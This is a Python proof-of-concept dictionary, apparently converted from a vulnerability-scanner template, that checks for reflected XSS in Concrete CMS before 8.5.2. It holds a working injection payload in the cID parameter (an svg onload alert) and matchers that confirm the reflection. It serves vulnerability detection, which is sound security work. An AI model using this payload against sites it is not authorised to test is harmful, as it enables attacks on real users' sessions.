# -*- coding: utf-8 -*-
# POC: Unauthenticated reflected XSS in preview_as_user function  [severity: medium]
# 源文件: 36 - T1.yml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'concrete-xss',
 'info': {'author': 'shifacyclewla,hackergautam',
          'description': 'The Concrete CMS < 8.5.2 is vulnerable to Reflected XSS using cID '
                         'parameter.',
          'name': 'Unauthenticated reflected XSS in preview_as_user function',
          'severity': 'medium',
          'tags': 'concrete,xss,cms',
          'reference': '- https://hackerone.com/reports/643442\n'
                       '- https://github.com/concrete5/concrete5/pull/7999\n'
                       '- https://twitter.com/JacksonHHax/status/1389222207805661187\n'},
 'requests': [{'method': 'GET',
               'path': ['{{BaseURL}}/ccm/system/panels/page/preview_as_user/preview?cID="></iframe><svg/onload=alert("{{randstr}}")>'],
               'matchers-condition': 'and',
               'matchers': [{'type': 'word',
                             'part': 'body',
                             'words': ['</iframe><svg/onload=alert("{{randstr}}")>']},
                            {'type': 'word', 'part': 'header', 'words': ['text/html']},
                            {'type': 'status', 'status': [200]}]}]}
